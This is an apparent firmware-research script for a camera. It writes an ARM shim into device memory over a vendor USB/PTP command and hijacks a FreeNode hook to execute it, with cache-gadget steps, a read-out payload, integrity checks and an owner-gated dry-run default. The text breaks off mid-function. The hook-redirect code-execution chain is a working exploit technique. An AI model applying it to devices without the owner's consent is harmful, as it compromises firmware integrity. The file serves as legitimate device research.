#!/usr/bin/env python3
"""sidc-payload.py — T-236 Phase B payload-round tool (OWNER-GATED; dry-run default).

This tool is the A8 deliverable of T-236: it writes a host-supplied A32 shim into
the F79 window through the validated 0x1027 Write arm, verifies it by read-back,
installs firmware-resident cache-maintenance gadgets through the +0x890 FreeNode
hook, installs the shim itself, and restores the installed hook.  Every stage is
printed by --plan; --run is refused unless BOTH --run and --i-understand-this-is-
owner-gated are supplied, and Phase B is NOT authorised by the static task.

Hard boundaries (the tool enforces them):
  * op 0x1027 only for window access (Send = read, Write = write);
  * op 0x1002 / 0x1014 for the PTP session only;
  * NO 0x1025 and NO 0x1021..0x1026 anywhere (no trigger op, no COLDDATA save);
  * window writes only at offsets >= 0x400 (nothing in the COLDDATA record);
  * the original +0x890 family is always restored and verified after every hook
    write, before the card may be reseated;
  * never use 0x4000114C (it clears SCTLR cache-enable bits).

Reseat resilience (T-240): the camera drops and re-raises its USB connection on
card-in, so --run opens the device at startup and reopens it after every owner
pause, and reopens reactively if a command hits a stale handle (USBError 19).
The PTP command sequence, the restore-first abort discipline and the owner gate
are unchanged; only the transport/recovery layer moves.  Evidence:
research/tooling/T-240-reseat-resilience.md (tests/t240-reseat-resilience.py).

Merged-gadget variant (T-241, SELECTABLE, NOT the default): --merged replaces
the two flash-resident cache gadgets (0x40002618 DCCISW, then 0x40002720
ICIALLU) with the single merged routine 0x40002740, which does DCCSW (clean L1 D
by set/way) + ICIALLU in one invocation.  That turns the three-pop round into
two pops and removes the reseat between them.  0x40002740 is UNREFERENCED
resident code: 0 indexed callers, 0 raw B/BL/BLX(imm) targeting it, no literal
word, no dispatcher-table entry (T-241 re-derivation; T-236 4.3; T-238 claim 4).
Invoking it would be its first-ever call - the variant's distinct qualitative
risk, stated in research/disassembly/T-241-merged-gadget-round.md.  The default
plan and its CLI output are untouched; the owner gate is unchanged.

Post-pop image check (T-244, Failure F66): the shim increments the counter word
at A+0x1C by design, so the checks taken AFTER the payload pop compare the five
instruction words and two literal words only; the counter's value and delta are
logged as the round's headline result.  Checks taken before the payload pop keep
the full 32-byte comparison, so a counter that moves early is still caught.
Every hook-family restore, in-flow and abort-path, logs its verification outcome.

Read-out variant (T-245, SELECTABLE, NOT the default): --readout replaces the
32-byte shim with the 280-byte read-out payload (63 instructions + 7 literals,
18 x 16-B install blocks at window offset 0x9FE) plus its 8 x 44-B slot region
and 14-word trailer at 0xBFE (26 x 16-B pre-state blocks).  The round is the
merged recipe: P0 baseline (family, heads, placement AND output-region stability
double-reads, COLDDATA tail) -> P1 the 18 code + 26 output block writes and their
read-back verification -> P2 the merged pop under 0x40002740 (the free must
happen; the counter/MAGIC/slots must NOT move) -> P3 the payload pop under
0x40E4E900 and the read-back sweep -> P4 final reads.  The payload's counter is
seed+n even beyond the cap; the index saturates at 8.  The sweep verifies the
counter/index/LAST triple, MAGIC 0x52454144 ("READ"), the free-head ring
(slot[i].free_head = i==0 ? F0 : slot[i-1].node), the slot/record agreement and
the pre-pop head baseline, and it classifies PASS / INCONCLUSIVE / ANOMALY per
T-245 section 8.  The image is hash-pinned; the tool installs those exact bytes
and never re-encodes them.

T-245 section 8 check 7 says "T.F0/T.U0 equal the host's pre-pop baseline heads
(0x121A read at P0)".  That reference point cannot hold in a two-pop round: the
merged pop already pushed nodes, so the payload's F0/U0 are the P3 pre-payload
heads.  This tool compares against the P3 pre-payload read and logs it; see
research/tooling/T-246-readout-encoding.md.

Evidence and design (all static, at repo HEAD ec7d701):
  research/disassembly/T-236-payload-round.md
  research/disassembly/T-234-freenode-hook-target.md
  research/disassembly/T-216-0x1027-window-map.md
  research/disassembly/T-221-payload-acceptance.md
  research/hardware/t226-ddi0406c-tre-semantics.md

Usage (dry-run; no USB access):
  python3 -I tools/h12/sidc-payload.py --plan
  python3 -I tools/h12/sidc-payload.py --check-image

Owner-gated live use (NOT part of T-236):
  python3 -I tools/h12/sidc-payload.py --run --i-understand-this-is-owner-gated
  python3 -I tools/h12/sidc-payload.py --restore --i-understand-this-is-owner-gated
"""
from __future__ import annotations

import argparse
import hashlib
import importlib.util
import os
import struct
import sys
import time

# --- validated constants (T-214/T-215/T-216/T-221/T-234/T-236) --------------

VID, PID = 0x04CB, 0x030A
REC_BASE = 0x40E4DF02           # F79 write window base
OP_RDWR = 0x1027                # P1 = (mode<<16)|offset ; mode 0 = Send, 1 = Write
OP_OPEN = 0x1002
OP_CLOSE = 0x1014
WINDOW_OFF_MAX = 0xFFFF
RECORD_HI = 0x400               # COLDDATA record: never write below this offset

HOOK_OFF = 0x122A               # 16-byte block; dword 1 = [VFS+0x890]
FAMILY = [0x4005B8E4, 0x4005B90C, 0x4005B72C, 0x40E62C58]  # installed block

#: Placement chosen by T-236: window offset 0x9FE, VA 0x40E4E900.
#: 0x40E4E900 mod 4 == 0 (A32 entry); 0x9FE mod 4 == 2; the whole 32-byte
#: image and the counter live in the 64-byte D line [0x900,0x940).
PLACE_OFF = 0x9FE
PLACE_VA = REC_BASE + PLACE_OFF          # 0x40E4E900
COUNTER_VA = PLACE_VA + 0x1C             # 0x40E4E91C
COUNTER_SEED = 0x5A5A0000
TAIL_TARGET = 0x4005B90C                 # the installed FreeNode hook (returns 1)

#: The five A32 instructions and the three literal words (T-236 A6).
PAYLOAD_WORDS = [
    0xE59F200C,   # ldr r2, [pc, #12]   ; r2 = &COUNTER (literal at +0x14)
    0xE5923000,   # ldr r3, [r2]
    0xE2833001,   # add r3, r3, #1
    0xE5823000,   # str r3, [r2]
    0xE59FF000,   # ldr pc, [pc, #0]    ; tail-branch to TAIL_TARGET (literal at +0x18)
    COUNTER_VA,   # +0x14 literal: address of COUNTER
    TAIL_TARGET,  # +0x18 literal: 0x4005B90C (bit 0 = 0 -> A32)
    COUNTER_SEED, # +0x1C COUNTER
]
PAYLOAD = b"".join(struct.pack("<I", w) for w in PAYLOAD_WORDS)
PAYLOAD_SHA256 = "8cb2372700b74ff8806fa133e9605d4bce38b5b04ade1273e73362db12697dd7"

#: Index of the counter word inside PAYLOAD_WORDS: the word at A+0x1C.  The
#: shim increments it on every invocation by design, so a post-pop comparison
#: that includes it can never pass a successful round (Failure F66).
PAYLOAD_COUNTER_INDEX = 0x1C // 4     # == len(PAYLOAD_WORDS) - 1


def payload_image_ok(got: list[int] | None, exempt_counter: bool = False) -> bool:
    """True if a read-back placement image equals the A6 payload.

    ``exempt_counter`` drops the counter word at A+0x1C from the comparison.
    The payload itself increments that word, so the checks taken AFTER the
    payload pop use the exemption; every earlier check keeps the full 32-byte
    comparison and still catches a counter that moved before the payload ran.
    """
    if got is None:
        return False
    n = PAYLOAD_COUNTER_INDEX if exempt_counter else len(PAYLOAD_WORDS)
    return got[:n] == PAYLOAD_WORDS[:n]


def result_line(counter: int | None) -> str:
    """The round's headline: the counter value and its delta from the seed."""
    if counter is None:
        return "ROUND RESULT: counter unreadable - n is UNKNOWN"
    delta = (counter - COUNTER_SEED) & 0xFFFFFFFF
    return (f"ROUND RESULT: counter {counter:#010x} - delta +{delta} from the "
            f"seed {COUNTER_SEED:#010x}")


#: The two flash-resident gadgets the report grades (A2/A4).  The merged
#: 0x40002740 variant is documented but not the default (see A8 in the report).
GADGET_D = 0x40002618   # DCCISW (clean+invalidate L1 D by set/way), returns 0x2000
GADGET_I = 0x40002720   # ICIALLU + DSB + ISB, leaves r0 = rec (>= 0)

#: T-241 merged variant: one call does DCCSW (clean L1 D by set/way) + ICIALLU.
#: mov r3,lr; bl 0x40002660; mov lr,r3; b 0x40002720.  Returns r0 = 0x2000
#: (positive, not 1), clobbers r0/r3/flags, restores lr, uses no stack.
#: UNREFERENCED resident code: 0 indexed callers, 0 raw B/BL/BLX(imm), no
#: literal word and no dispatcher-table entry reach it.  Selecting --merged
#: would be its first-ever invocation.
MERGED_GADGET = 0x40002740

# --- T-245 read-out variant (SELECTABLE, NOT the default) -------------------
# The 280-byte read-out payload: 63 instructions + 7 literals, 18 x 16-B install
# blocks at the T-236 placement, and the 8 x 44-B slot region + 14-word trailer
# it writes at every k=0 free.  The image is the T-245 dual-encoded image,
# hash-pinned; this tool installs those exact bytes and never re-encodes them.
RO_A_OFF = PLACE_OFF                     # 0x09FE (the T-236 placement)
RO_A_VA = PLACE_VA                       # 0x40E4E900
RO_CODE_LEN = 0x118                      # 70 words
RO_INSTALL_LEN = 0x120                   # 18 x 16 B; 8 B zero pad after the image
RO_CODE_BLOCKS = RO_INSTALL_LEN // 16    # 18
RO_IMAGE_SHA256 = "66e37acf45f10e2806c3623204b3c139868c5b92e7ec78a61266553c655acc43"

#: 70 words = 63 instructions + 7 literals, in VA order from 0x40E4E900 (the
#: per-row offset is the install block's window offset).  The tool verifies this
#: list against RO_IMAGE_SHA256 before any use; the trailing two words of the
#: 18th install block are zero padding, added by readout_install_blocks().
RO_IMAGE_WORDS = [
    # 0x09FE
    0xE59F20F8, 0xE5923000, 0xE2833001, 0xE5823000,   # ctr++; ldr/lsl
    # 0x0A0E
    0xE59F20F0, 0xE5821000, 0xE59F20E4, 0xE5923000,   # LAST=node; idx
    # 0x0A1E
    0xE3530008, 0x2A000032, 0xE283C001, 0xE582C000,   # cmp #8; bhs tail
    # 0x0A2E
    0xE083C183, 0xE08CC083, 0xE1A0C10C, 0xE59F30C8,   # 44*idx; &OUT
    # 0x0A3E
    0xE083C00C, 0xE15C0003, 0x1A000013, 0xE59F30BC,   # dst; bne snap; VFS
    # 0x0A4E
    0xE593287C, 0xE58C2160, 0xE5932880, 0xE58C2164,   # trailer F0/U0
    # 0x0A5E
    0xE5932884, 0xE58C2168, 0xE5932888, 0xE58C216C,   # stride/capacity
    # 0x0A6E
    0xE58C0170, 0xE59022A0, 0xE58C2174, 0xE59022B0,   # rec; root; cwd
    # 0x0A7E
    0xE58C2178, 0xE590229C, 0xE58C217C, 0xE5902038,   # disc; desc
    # 0x0A8E
    0xE58C2180, 0xE59F2078, 0xE58C2184, 0xE58C1000,   # MAGIC; slot node
    # 0x0A9E
    0xE5913000, 0xE58C3004, 0xE5913004, 0xE58C3008,   # node fields
    # 0x0AAE
    0xE5913008, 0xE58C300C, 0xE591300C, 0xE58C3010,
    # 0x0ABE
    0xE5913020, 0xE58C3014, 0xE5913024, 0xE58C3018,
    # 0x0ACE
    0xE5913038, 0xE58C301C, 0xE591306C, 0xE58C3020,
    # 0x0ADE
    0xE5913070, 0xE58C3024, 0xE59F3020, 0xE593387C,   # flags; free head
    # 0x0AEE
    0xE58C3028, 0xE59FF000, 0xE320F000, 0x4005B90C,   # tail-branch
    # 0x0AFE (literals)
    0x40E4EC88, 0x40E4EC8C, 0x40E4EC90, 0x40E4EB00,
    # 0x0B0E (literals)
    0x40E4E8A0, 0x52454144,
]

#: The output region: 8 slots of 11 words (44 B) + a 14-word trailer, 64-B
#: aligned, 0x1A0 B = 26 x 16-B blocks.  All offsets are window-relative.
RO_OUT_OFF = 0x0BFE                      # VA 0x40E4EB00
RO_OUT_VA = REC_BASE + RO_OUT_OFF
RO_OUT_LEN = 0x1A0
RO_OUT_BLOCKS = RO_OUT_LEN // 16         # 26
RO_CAP = 8                               # slot cap; INDEX saturates here
RO_SLOT_WORDS = 11                       # 44 B per slot
RO_TRAILER_OFF = 0x0D5E                  # VA 0x40E4EC60
RO_TRAILER_WORD = (RO_TRAILER_OFF - RO_OUT_OFF) // 4     # 88
RO_MAGIC = 0x52454144                    # "READ"
RO_SEED = COUNTER_SEED                   # 0x5A5A0000
RO_STATE_OFF = 0x0D86                    # [counter, index, last, pad]
RO_INDEX_OFF = 0x0D8A
RO_LAST_OFF = 0x0D8E
RO_PAD_OFF = 0x0D92
RO_COUNTER_WORD = (RO_STATE_OFF - RO_OUT_OFF) // 4       # 98
RO_HEADS_OFF = 0x121A                    # VFS+0x87C (free) / +0x880 (in-use)
RO_TAIL_OFF = 0x3F0                      # COLDDATA tail block (byte-14 health)

#: Read-out round abort/result codes (distinct from the other variants and from
#: EXIT_LINK_LOST/EXIT_CLEANUP_FAILED).  The suite asserts these by name.
RC_RO_BASELINE_HOOK = 80
RC_RO_BASELINE_HEADS = 81
RC_RO_STABILITY = 82
RC_RO_CODE_WRITE = 83
RC_RO_OUT_WRITE = 84
RC_RO_READBACK = 85
RC_RO_MERGED_INSTALL = 86
RC_RO_MERGED_NO_FREE = 87
RC_RO_MERGED_COUNTER = 88
RC_RO_MERGED_OUTPUT = 89
RC_RO_MERGED_RESTORE = 90
RC_RO_MERGED_POST_MOUNT = 91
RC_RO_PAYLOAD_INSTALL = 92
RC_RO_PAYLOAD_NO_FREE = 93
RC_RO_PAYLOAD_CODE = 94
RC_RO_PAYLOAD_RESTORE = 95
RC_RO_PAYLOAD_POST_MOUNT = 96
RC_RO_FINAL = 97
RC_RO_RESTORE_FAILED = 98
RC_RO_INCONCLUSIVE = 100
RC_RO_ANOMALY = 101


def hook_block(target: int) -> list[int]:
    """The 16-byte +0x890 block with a chosen dword 1, neighbours preserved."""
    return [FAMILY[0], target, FAMILY[2], FAMILY[3]]

def log(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}")

def _emit(kind: str, op: int = 0, params: list[int] | None = None, comment: str = "") -> None:
    """One machine-readable plan/command line plus an optional comment."""
    if kind == "CMD":
        line = f"CMD op=0x{op:04X}"
        for i, p in enumerate(params or [], start=1):
            line += f" p{i}=0x{p:08X}"
    else:
        line = f"# {kind}"
    if comment:
        line += f"  ; {comment}"
    print(line)

def _check_image() -> int:
    if len(PAYLOAD) != 32:
        print(f"FAIL: payload length {len(PAYLOAD)} != 32")
        return 1
    sha = hashlib.sha256(PAYLOAD).hexdigest()
    print(f"payload words: {' '.join(f'{w:08X}' for w in PAYLOAD_WORDS)}")
    print(f"payload bytes: {PAYLOAD.hex()}")
    print(f"payload sha256: {sha}")
    if sha != PAYLOAD_SHA256:
        print(f"FAIL: SHA-256 differs from the recorded {PAYLOAD_SHA256}")
        return 1
    if PLACE_VA % 4 != 0:
        print(f"FAIL: entry {PLACE_VA:#x} is not A32-aligned")
        return 1
    if TAIL_TARGET & 1:
        print("FAIL: tail target has bit 0 set (Thumb)")
        return 1
    if PLACE_VA + 8 + 12 != PLACE_VA + 0x14:
        print("FAIL: lit_ctr offset")
        return 1
    if PLACE_VA + 0x10 + 8 + 0 != PLACE_VA + 0x18:
        print("FAIL: lit_orig offset")
        return 1
    print("image checks PASS")
    return 0


# --- T-245 read-out image and output region ---------------------------------
def readout_image() -> bytes:
    """The hash-pinned 0x118-byte read-out image (installed verbatim)."""
    return b"".join(struct.pack("<I", w) for w in RO_IMAGE_WORDS)


def readout_install_blocks() -> list[list[int]]:
    """The 18 x 16-B install blocks (the image, then 8 B of zero padding)."""
    words = list(RO_IMAGE_WORDS) + [0] * ((RO_INSTALL_LEN - RO_CODE_LEN) // 4)
    return [words[4 * i:4 * i + 4] for i in range(RO_CODE_BLOCKS)]


def readout_prestate_words() -> list[int]:
    """The output region as the host writes it at P1: zeros except the counter seed.

    The seed word is the only non-zero word, so MAGIC == 0 and INDEX == 0 are the
    unambiguous "the payload has not run" markers.
    """
    words = [0] * (RO_OUT_LEN // 4)
    words[RO_COUNTER_WORD] = RO_SEED
    return words


def readout_prestate_blocks() -> list[list[int]]:
    words = readout_prestate_words()
    return [words[4 * i:4 * i + 4] for i in range(RO_OUT_BLOCKS)]


def readout_blocks_flat(blocks: list[list[int]]) -> list[int]:
    """Flatten a 26 x 4-word capture into the region's 104 words (word order)."""
    flat: list[int] = []
    for b in blocks:
        flat.extend(int(w) & 0xFFFFFFFF for w in b)
    if len(flat) != RO_OUT_LEN // 4:
        raise ValueError(f"expected {RO_OUT_LEN // 4} output words, got {len(flat)}")
    return flat


def _check_image_readout() -> int:
    """Verify the read-out image, its tiling and its literal/branch arithmetic."""
    img = readout_image()
    sha = hashlib.sha256(img).hexdigest()
    print(f"readout image: {len(RO_IMAGE_WORDS)} words, {len(img)} B, "
          f"{RO_CODE_BLOCKS} x 16-B install blocks, entry {RO_A_VA:#010x}")
    print(f"readout image sha256: {sha}")
    fails: list[str] = []

    def need(ok: bool, msg: str) -> None:
        if not ok:
            fails.append(msg)

    need(len(img) == RO_CODE_LEN, f"image length {len(img)} != {RO_CODE_LEN}")
    need(sha == RO_IMAGE_SHA256, "SHA-256 differs from the T-245 pin")
    need(RO_A_VA % 4 == 0, "entry is not A32-aligned")
    need(RO_A_OFF % 4 == 2, "window offset is not 2 mod 4 (0x9FE expected)")
    need(RO_A_OFF >= RECORD_HI, "the code would be written below the COLDDATA record")
    need(RO_A_OFF + RO_INSTALL_LEN <= RO_OUT_OFF,
         "the 18-block install would overlap the output region")
    need(RO_OUT_OFF >= RECORD_HI, "the output region would be written below 0x400")
    need(RO_OUT_OFF + RO_OUT_LEN <= WINDOW_OFF_MAX,
         "the output region leaves the 16-bit window")
    # the window base REC_BASE is 2 mod 4, so alignment is a VA property: every
    # 0xBFE + 16i read must land on a 16-B boundary in VA space.
    need(RO_OUT_VA % 16 == 0 and RO_OUT_LEN % 16 == 0,
         "the output region is not 16-B aligned in VA space")
    need((RO_OUT_VA + RO_OUT_LEN) % 16 == 0, "the output region end is not 16-B aligned")
    need(RO_OUT_OFF + RO_OUT_LEN <= 0x0D9E,
         "the output region exceeds the T-245 extent [0xBFE, 0xD9E)")

    # every PC-relative literal load: target inside the pool, value recomputed
    loads = 0
    for i, w in enumerate(RO_IMAGE_WORDS):
        if (w & 0x0F7F0000) == 0x051F0000 and ((w >> 12) & 0xF) != 15:
            va = RO_A_VA + 4 * i
            target = va + 8 + (w & 0xFFF)
            loads += 1
            if not (RO_A_VA + 0xFC <= target < RO_A_VA + RO_CODE_LEN):
                fails.append(f"literal load at {va:#x} -> {target:#x} outside the pool")
                continue
            if (target - RO_A_VA) % 4:
                fails.append(f"literal load at {va:#x} targets an unaligned word")
    # 7 data literal loads (VFS is loaded twice) + the tail LDR pc
    need(loads == 7, f"{loads} PC-relative data literal loads, expected 7")

    # the two conditional branches stay inside the image
    branches = 0
    for i, w in enumerate(RO_IMAGE_WORDS):
        if (w >> 25) & 7 == 5 and (w >> 28) & 0xF != 0xF:
            va = RO_A_VA + 4 * i
            off = w & 0xFFFFFF
            if off & 0x800000:
                off -= 1 << 24
            tgt = va + 8 + 4 * off
            branches += 1
            need(RO_A_VA <= tgt < RO_A_VA + RO_CODE_LEN,
                 f"branch at {va:#x} -> {tgt:#x} outside the image")
    need(branches == 2, f"{branches} conditional branches, expected 2")
    need(RO_IMAGE_WORDS[9] == 0x2A000032 and RO_IMAGE_WORDS[18] == 0x1A000013,
         "the bhs/bne encodings drifted")

    # the tail-branch and the 7 literals
    need(RO_IMAGE_WORDS[63] == TAIL_TARGET, "the tail literal is not 0x4005B90C")
    need(RO_IMAGE_WORDS[63] & 1 == 0, "the tail target has bit 0 set (Thumb)")
    need(RO_IMAGE_WORDS[64] == RO_A_VA + 0x388, "the &COUNTER literal drifted")
    need(RO_IMAGE_WORDS[65] == RO_A_VA + 0x38C, "the &INDEX literal drifted")
    need(RO_IMAGE_WORDS[66] == RO_A_VA + 0x390, "the &LAST literal drifted")
    need(RO_IMAGE_WORDS[67] == RO_OUT_VA, "the OUT literal drifted")
    need(RO_IMAGE_WORDS[68] == 0x40E4E8A0, "the VFS literal drifted")
    need(RO_IMAGE_WORDS[69] == RO_MAGIC, "the MAGIC literal drifted")
    for w in (RO_IMAGE_WORDS[64], RO_IMAGE_WORDS[65], RO_IMAGE_WORDS[66], RO_IMAGE_WORDS[67]):
        need(RO_OUT_VA <= w < RO_OUT_VA + RO_OUT_LEN,
             f"literal {w:#010x} is outside the output region")

    # the install blocks tile the image + padding to 0xB1E
    blocks = readout_install_blocks()
    need(len(blocks) == RO_CODE_BLOCKS, "the install block count drifted")
    need([w for b in blocks for w in b][:len(RO_IMAGE_WORDS)] == list(RO_IMAGE_WORDS),
         "the install blocks do not start with the image")
    need([w for b in blocks for w in b][len(RO_IMAGE_WORDS):] == [0, 0],
         "the install padding is not two zero words")
    pre = readout_prestate_blocks()
    need(len(pre) == RO_OUT_BLOCKS and sum(w != 0 for b in pre for w in b) == 1,
         "the output pre-state is not zeros + the counter seed")
    need(pre[RO_COUNTER_WORD // 4][RO_COUNTER_WORD % 4] == RO_SEED,
         "the pre-state seed is not at 0xD86")

    for msg in fails:
        print(f"FAIL: {msg}")
    if fails:
        return 1
    print("readout image checks PASS")
    return 0


def plan() -> int:
    """Print every command of the two-pop payload round; send nothing."""
    print("# T-236 payload round — DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 D-clean gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_D),
          f"install D gadget {GADGET_D:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = D gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [0x121A], "post-D heads (the free must have happened)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-D hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-D placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-D placement block B / counter untouched")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 I-invalidate gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_I),
          f"install I gadget {GADGET_I:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = I gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait")
    _emit("CMD", OP_RDWR, [0x121A], "post-I heads")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-I hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-I placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-I placement block B / counter seed")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="4 execute the host payload")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "freshness: placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "freshness: placement block B / counter seed")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-payload hook block")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete — nothing was sent")
    return 0

def plan_merged() -> int:
    """Print the T-241 merged-gadget round (TWO pops); send nothing.

    Distinct from plan(): one pop under 0x40002740 replaces the two pops under
    the referenced 0x40002618/0x40002720 pair, so one owner reseat pair (out/in)
    is removed.  The post-merged-pop head read must differ from the pre-pop
    read: that is the live proof that the merged invocation ran and returned
    >= 0 before the hook is restored.  0x40002740 is unreferenced code; this
    round would be its first-ever call.
    """
    print("# T-241 merged-gadget round (TWO pops) - DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print(f"# merged gadget {MERGED_GADGET:#010x}: DCCSW (clean set/way) + ICIALLU in one call.")
    print("# WARNING: that routine is UNREFERENCED resident code (0 indexed callers, 0 raw")
    print("# B/BL/BLX(imm), no literal, no dispatcher entry).  This round would be its")
    print("# first-ever invocation - see research/disassembly/T-241-merged-gadget-round.md.")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [0x121A], "pre-merged-pop heads (baseline for the must-move check)")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [0x121A], "post-merged-pop heads (MUST differ from pre; no free -> abort)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-merged-pop placement block A (must be the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-merged-pop placement block B")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C],
          "post-merged-pop COUNTER (must stay seed: the payload has not run)")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 the payload pop under the host shim")
